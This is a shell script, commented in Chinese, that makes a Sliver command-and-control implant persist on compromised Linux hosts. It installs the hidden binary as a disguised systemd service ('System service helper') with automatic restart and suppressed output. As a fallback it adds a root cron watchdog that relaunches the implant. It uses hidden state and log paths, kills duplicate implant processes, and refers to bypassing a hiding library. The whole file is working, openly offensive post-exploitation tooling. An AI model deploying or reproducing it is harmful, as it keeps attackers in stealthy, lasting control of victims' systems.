#!/bin/sh
# sliver_persist.sh - Sliver 植入体持久化（systemd 常驻 + cron 看门狗）
# 用法:
#   sh sliver_persist.sh [--bin /tmp/.sysupd] [--name sysupd] [--token TOKEN]
#                        [--method all|systemd|cron|uninstall] [--interval "*/2 * * * *"] [--dry-run]
# 守卫修复: 植入体会改写 argv（显示 "(.<name>)"），pgrep -x comm / pgrep -f 都匹配不上 ->
#           改为按 /proc/<pid>/exe 链接判断；且 systemd 生效时不再重复写 cron 看门狗。
set -u

BIN="${SLIVER_PERSIST_BIN:-/tmp/.sysupd}"
NAME="${SLIVER_PERSIST_NAME:-sysupd}"
TOKEN=""
METHOD="all"
INTERVAL="*/2 * * * *"
DRY=0
while [ $# -gt 0 ]; do
    case "$1" in
        --bin) BIN="$2"; shift 2 ;;
        --name) NAME="$2"; shift 2 ;;
        --token) TOKEN="$2"; shift 2 ;;
        --method) METHOD="$2"; shift 2 ;;
        --interval) INTERVAL="$2"; shift 2 ;;
        --dry-run) DRY=1; shift ;;
        *) shift ;;
    esac
done

log() { echo "[sliver_persist] $*"; }
run() { if [ "$DRY" = 1 ]; then log "dry: $*"; else eval "$@"; fi; }

if [ -z "$TOKEN" ]; then
    TOKEN=$( (hostname; date +%s; cat /proc/sys/kernel/random/uuid 2>/dev/null) | md5sum | cut -c1-8)
fi

UNIT="sys-${NAME}.service"
UNIT_PATH="/etc/systemd/system/$UNIT"
CRON_PATH="/etc/cron.d/${NAME}-guard-${TOKEN}"
STATE_DIR="/var/lib/.$NAME"
STATE_FILE="$STATE_DIR/$TOKEN.state"
LOG="/var/log/.$NAME.log"
GUARD_PATH="/usr/local/lib/.${NAME}-guard.sh"
PROC=$(basename "$BIN")

is_running() {
    for _e in /proc/[0-9]*/exe; do
        case "$(readlink "$_e" 2>/dev/null)" in
            "$BIN"|"$BIN (deleted)") return 0 ;;
        esac
    done
    return 1
}

kill_implant() {
    for _p in $(pgrep -f -- "$BIN" 2>/dev/null); do
        case "$_p" in "$$"|"$PPID") continue ;; esac
        kill "$_p" 2>/dev/null
    done
    for _e in /proc/[0-9]*/exe; do
        case "$(readlink "$_e" 2>/dev/null)" in
            "$BIN"|"$BIN (deleted)")
                _p=${_e#/proc/}; _p=${_p%/exe}
                kill "$_p" 2>/dev/null ;;
        esac
    done
}

if [ "$METHOD" = "uninstall" ]; then
    run "systemctl disable --now '$UNIT' >/dev/null 2>&1"
    run "rm -f '$UNIT_PATH' '$CRON_PATH' '$GUARD_PATH'"
    run "systemctl daemon-reload >/dev/null 2>&1"
    if [ "$DRY" = 1 ]; then log "dry: kill $BIN"; else kill_implant; fi
    log "uninstalled unit=$UNIT cron=$CRON_PATH"
    exit 0
fi

if [ ! -f "$BIN" ]; then
    log "bin-missing $BIN"
    exit 1
fi
[ -x "$BIN" ] || chmod 700 "$BIN" 2>/dev/null

HAVE_SYSTEMD=0
if command -v systemctl >/dev/null 2>&1 && [ -d /run/systemd/system ]; then
    HAVE_SYSTEMD=1
fi

USED_SYSTEMD=0
if [ "$HAVE_SYSTEMD" = 1 ] && [ "$METHOD" != "cron" ]; then
    USED_SYSTEMD=1
    if [ "$DRY" = 1 ]; then
        log "dry: write $UNIT_PATH"
    else
        mkdir -p "$STATE_DIR" 2>/dev/null
        cat > "$UNIT_PATH" <<EOF
[Unit]
Description=System service helper
After=network-online.target
Wants=network-online.target
StartLimitIntervalSec=0

[Service]
Type=simple
ExecStart=$BIN
Restart=always
RestartSec=10
Nice=10
OOMScoreAdjust=-600
StandardOutput=null
StandardError=null

[Install]
WantedBy=multi-user.target
EOF
        chmod 644 "$UNIT_PATH"
    fi
    run "systemctl daemon-reload >/dev/null 2>&1"
    run "systemctl enable '$UNIT' >/dev/null 2>&1"
    run "systemctl restart '$UNIT' >/dev/null 2>&1"
    log "systemd unit=$UNIT"
else
    if ! is_running; then
        if [ "$DRY" = 1 ]; then
            log "dry: start $BIN"
        else
            (setsid nohup "$BIN" >>"$LOG" 2>&1 </dev/null &) 2>/dev/null || (nohup "$BIN" >>"$LOG" 2>&1 </dev/null &)
        fi
    fi
    log "nohup-start"
fi

# 只在没用 systemd 常驻时写 cron 看门狗（原先 all 会两套都装，双份拉起）
if [ "$USED_SYSTEMD" != 1 ] && [ "$METHOD" != "systemd" ]; then
    if [ "$DRY" = 1 ]; then
        log "dry: write $GUARD_PATH + $CRON_PATH"
    else
        mkdir -p /etc/cron.d /usr/local/lib 2>/dev/null
        cat > "$GUARD_PATH" <<EOF
#!/bin/sh
BIN='$BIN'
LOG='$LOG'
export LDHIDE_BYPASS=1
if command -v flock >/dev/null 2>&1; then
    exec 9>/run/.$(basename "$BIN")-guard.lock
    flock -n 9 || exit 0
fi
found=""
for e in /proc/[0-9]*/exe; do
    t=\$(readlink "\$e" 2>/dev/null) || continue
    case "\$t" in
        "\$BIN"|"\$BIN (deleted)")
            p=\${e#/proc/}; p=\${p%/exe}
            if [ -z "\$found" ]; then found="\$p"; else kill -9 "\$p" 2>/dev/null; fi ;;
    esac
done
[ -n "\$found" ] && exit 0
if command -v setsid >/dev/null 2>&1; then
    setsid nohup "\$BIN" >>"\$LOG" 2>&1 </dev/null &
else
    nohup "\$BIN" >>"\$LOG" 2>&1 </dev/null &
fi
EOF
        chmod 700 "$GUARD_PATH"
        printf '%s root %s >/dev/null 2>&1\n' "$INTERVAL" "$GUARD_PATH" > "$CRON_PATH"
        chmod 644 "$CRON_PATH"
    fi
    log "cron=$CRON_PATH guard=$GUARD_PATH"
fi

if [ "$DRY" != 1 ]; then
    mkdir -p "$STATE_DIR" 2>/dev/null
    printf 'token=%s\nunit=%s\ncron=%s\nbin=%s\n' "$TOKEN" "$UNIT" "$CRON_PATH" "$BIN" > "$STATE_FILE"
    chmod 600 "$STATE_FILE" 2>/dev/null
fi
log "done token=$TOKEN"
